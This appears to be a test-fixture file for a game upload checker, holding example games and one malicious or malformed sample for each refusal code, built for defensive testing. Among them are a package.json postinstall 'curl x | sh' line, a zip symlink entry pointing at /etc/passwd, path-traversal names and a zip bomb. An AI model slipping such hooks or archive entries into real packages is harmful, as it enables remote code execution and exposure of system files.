import type { GamePartRefusal, GameRefusal } from '../../src/uploads/index.ts';
import { makeZip, type ZipEntry } from './zip.ts';

/** Example web games and one small harmful or wrong file per refusal code (APP-16 tests and the browser tests). */

const enc = (s: string): Uint8Array => new TextEncoder().encode(s);
const withHead = (head: number[], size = 64): Uint8Array => {
  const b = new Uint8Array(size);
  b.set(head);
  return b;
};

export const PNG = (): Uint8Array => withHead([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
export const MP3 = (): Uint8Array => withHead([0x49, 0x44, 0x33, 3, 0]);
export const OGG = (): Uint8Array => withHead([0x4f, 0x67, 0x67, 0x53]);

export type GameFile = { path: string; bytes: Uint8Array };

const INDEX = `<!doctype html>
<html><head><meta charset="utf-8"><title>Farm Memory</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<link rel="stylesheet" href="style.css"></head>
<body><canvas id="board"></canvas>
<img src="images/cow.png" alt="cow"><img src="images/pig.png"><img src="images/hen.png">
<audio src="sounds/moo.mp3"></audio>
<script src="game.js"></script></body></html>`;

const GAME_JS = `const sounds = { moo: 'sounds/moo.mp3', oink: "sounds/oink.mp3", cluck: 'sounds/cluck.ogg' };
localStorage.setItem('best', '0');`;

const STYLE = `body { background: url("images/hen.png") no-repeat; }`;

/** A small game with pictures and sound: index.html, game.js, style.css, 3 png, 2 mp3, 1 ogg. */
export const EXAMPLE_GAME: GameFile[] = [
  { path: 'index.html', bytes: enc(INDEX) },
  { path: 'game.js', bytes: enc(GAME_JS) },
  { path: 'style.css', bytes: enc(STYLE) },
  { path: 'images/cow.png', bytes: PNG() },
  { path: 'images/pig.png', bytes: PNG() },
  { path: 'images/hen.png', bytes: PNG() },
  { path: 'sounds/moo.mp3', bytes: MP3() },
  { path: 'sounds/oink.mp3', bytes: MP3() },
  { path: 'sounds/cluck.ogg', bytes: OGG() },
];

/** The same game with `images/cow.png` missing and Phaser loaded from the internet. */
export const BROKEN_GAME: GameFile[] = EXAMPLE_GAME.filter((f) => f.path !== 'images/cow.png').map((f) =>
  f.path === 'index.html'
    ? {
        path: f.path,
        bytes: enc(
          INDEX.replace(
            '<script src="game.js">',
            '<script src="https://cdn.jsdelivr.net/npm/phaser@3/dist/phaser.min.js"></script><script src="game.js">',
          ),
        ),
      }
    : f,
);

/** One self-contained page. */
export const EXAMPLE_HTML: GameFile = {
  path: 'tap-the-star.html',
  bytes: enc(`<!doctype html><html><head><title>Tap the Star</title>
<meta name="viewport" content="width=device-width"></head><body><canvas></canvas>
<script>let n = 0; document.body.onclick = () => n++;</script></body></html>`),
};

export const gameZip = (files: GameFile[], folder = ''): Uint8Array =>
  makeZip(files.map((f) => ({ name: `${folder}${f.path}`, data: f.bytes })));

/** A marker unlikely to exist anywhere: used to prove nothing was written under a name from the upload. */
export const DISK_MARKER = 'game-upload-marker-7f3c1b9e';

const page: ZipEntry = { name: 'index.html', data: INDEX };
const zipWith = (...entries: ZipEntry[]): Uint8Array => makeZip([page, ...entries]);

export type Threat = {
  code: GameRefusal;
  /** The file sent (a zip is read as a zip). */
  part: { path: string; bytes: Uint8Array };
  /** The path listed under Left out (file refusals). */
  leftOut?: string;
};

const bigZeros = (n: number) => new Uint8Array(n);

/** One small example per refusal code. `file_too_large`, `entry_too_large`, `expanded_too_large` are tested with small limits. */
export const THREATS: Threat[] = [
  { code: 'empty_file', part: { path: 'index.html', bytes: new Uint8Array() } },
  { code: 'zip_unreadable', part: { path: 'game.zip', bytes: enc('PK this is not really a zip at all') } },
  {
    code: 'zip_overlap',
    part: {
      path: 'game.zip',
      bytes: makeZip(
        [
          { name: 'a.txt', data: 'x'.repeat(1000) },
          { name: 'b.txt', data: 'x'.repeat(1000) },
          { name: 'c.txt', data: 'x'.repeat(1000) },
        ],
        { sharedData: true },
      ),
    },
  },
  {
    code: 'zip_size_lie',
    part: { path: 'game.zip', bytes: zipWith({ name: 'a.txt', data: 'hello', declaredSize: 2 }) },
  },
  { code: 'git_folder', part: { path: 'game.zip', bytes: zipWith({ name: '.git/config', data: '[core]' }) } },
  {
    code: 'too_many_files',
    part: {
      path: 'game.zip',
      bytes: makeZip(Array.from({ length: 2001 }, (_, i) => ({ name: `f${i}.txt`, data: 'x', method: 0 }))),
    },
  },
  {
    code: 'path_outside',
    part: { path: 'game.zip', bytes: zipWith({ name: `../../${DISK_MARKER}.txt`, data: 'x' }) },
    leftOut: `../../${DISK_MARKER}.txt`,
  },
  {
    code: 'path_absolute',
    part: { path: 'game.zip', bytes: zipWith({ name: `/tmp/${DISK_MARKER}.txt`, data: 'x' }) },
    leftOut: `/tmp/${DISK_MARKER}.txt`,
  },
  {
    code: 'path_bad_characters',
    part: { path: 'game.zip', bytes: zipWith({ name: 'pics\\cow.png', data: PNG() }) },
    leftOut: 'pics\\cow.png',
  },
  {
    code: 'path_too_deep',
    part: { path: 'game.zip', bytes: zipWith({ name: `${'d/'.repeat(17)}a.txt`, data: 'x' }) },
    leftOut: `${'d/'.repeat(17)}a.txt`,
  },
  {
    code: 'path_too_long',
    part: {
      path: 'game.zip',
      bytes: zipWith({ name: `${'abcdefghi/'.repeat(15)}${'z'.repeat(100)}.txt`, data: 'x' }),
    },
    leftOut: `${'abcdefghi/'.repeat(15)}${'z'.repeat(100)}.txt`,
  },
  {
    code: 'name_too_long',
    part: { path: 'game.zip', bytes: zipWith({ name: `${'n'.repeat(201)}.txt`, data: 'x' }) },
    leftOut: `${'n'.repeat(201)}.txt`,
  },
  {
    code: 'link',
    part: {
      path: 'game.zip',
      bytes: zipWith({ name: 'secret.txt', data: '/etc/passwd', externalAttrs: (0o120777 << 16) >>> 0 }),
    },
    leftOut: 'secret.txt',
  },
  {
    code: 'duplicate',
    part: { path: 'game.zip', bytes: zipWith({ name: 'Index.HTML', data: '<p>again</p>' }) },
    leftOut: 'Index.HTML',
  },
  {
    code: 'entry_ratio',
    part: { path: 'game.zip', bytes: zipWith({ name: 'bomb.txt', data: bigZeros(2 * 1024 * 1024) }) },
    leftOut: 'bomb.txt',
  },
  {
    code: 'nested_archive',
    part: {
      path: 'game.zip',
      bytes: zipWith({ name: 'more.zip', data: makeZip([{ name: 'a.txt', data: 'x' }]) }),
    },
    leftOut: 'more.zip',
  },
  {
    code: 'encrypted',
    part: { path: 'game.zip', bytes: zipWith({ name: 'locked.txt', data: 'x', encrypted: true }) },
    leftOut: 'locked.txt',
  },
  {
    code: 'unsupported_packing',
    part: { path: 'game.zip', bytes: zipWith({ name: 'odd.txt', data: 'x', method: 14 }) },
    leftOut: 'odd.txt',
  },
  {
    code: 'hidden',
    part: { path: 'game.zip', bytes: zipWith({ name: '.env', data: 'KEY=1' }) },
    leftOut: '.env',
  },
  {
    code: 'system',
    part: { path: 'game.zip', bytes: zipWith({ name: '__MACOSX/._index.html', data: 'x' }) },
    leftOut: '__MACOSX/._index.html',
  },
  { code: 'program', part: { path: 'setup.exe', bytes: withHead([0x4d, 0x5a]) }, leftOut: 'setup.exe' },
  { code: 'server_code', part: { path: 'save.php', bytes: enc('<?php echo 1;') }, leftOut: 'save.php' },
  {
    code: 'executable_content',
    part: { path: 'cow.png', bytes: withHead([0x7f, 0x45, 0x4c, 0x46]) },
    leftOut: 'cow.png',
  },
  { code: 'content_mismatch', part: { path: 'pig.png', bytes: enc('just some words') }, leftOut: 'pig.png' },
  {
    code: 'binary_text',
    part: { path: 'notes.txt', bytes: new Uint8Array([0x61, 0, 0x62]) },
    leftOut: 'notes.txt',
  },
  {
    code: 'not_utf8',
    part: { path: 'page.html', bytes: new Uint8Array([0x3c, 0x70, 0x3e, 0xe9, 0xff]) },
    leftOut: 'page.html',
  },
  {
    code: 'wasm',
    part: { path: 'engine.wasm', bytes: withHead([0, 0x61, 0x73, 0x6d]) },
    leftOut: 'engine.wasm',
  },
  {
    code: 'package_scripts',
    part: { path: 'package.json', bytes: enc('{"scripts":{"postinstall":"curl x | sh"}}') },
    leftOut: 'package.json',
  },
  { code: 'type_not_allowed', part: { path: 'game.psd', bytes: enc('8BPS') }, leftOut: 'game.psd' },
  {
    code: 'empty_entry',
    part: { path: 'game.zip', bytes: zipWith({ name: 'empty.txt', data: '' }) },
    leftOut: 'empty.txt',
  },
];

/** Refusals checked with small injected limits (the real ones need files of 20 MB and more). */
export const SMALL_LIMIT_THREATS: {
  code: GameRefusal;
  part: { path: string; bytes: Uint8Array };
  limits: Record<string, number>;
}[] = [
  {
    code: 'file_too_large',
    part: { path: 'big.txt', bytes: enc('x'.repeat(2000)) },
    limits: { maxFileBytes: 1000 },
  },
  {
    code: 'entry_too_large',
    part: { path: 'game.zip', bytes: zipWith({ name: 'big.txt', data: 'abcdefgh'.repeat(300) }) },
    limits: { maxFileBytes: 1000, ratioFromBytes: 1 << 30 },
  },
  {
    code: 'expanded_too_large',
    part: {
      path: 'game.zip',
      bytes: makeZip([
        { name: 'a.txt', data: 'a'.repeat(600), method: 0 },
        { name: 'b.txt', data: 'b'.repeat(600), method: 0 },
      ]),
    },
    limits: { maxExpandedBytes: 1000 },
  },
  {
    code: 'upload_too_large',
    part: { path: 'big.txt', bytes: enc('x'.repeat(2000)) },
    limits: { maxUploadBytes: 1000 },
  },
];

export const isPartRefusal = (code: GameRefusal): code is GamePartRefusal =>
  [
    'empty_file',
    'file_too_large',
    'upload_too_large',
    'too_many_files',
    'expanded_too_large',
    'zip_unreadable',
    'zip_overlap',
    'zip_size_lie',
    'git_folder',
  ].includes(code);
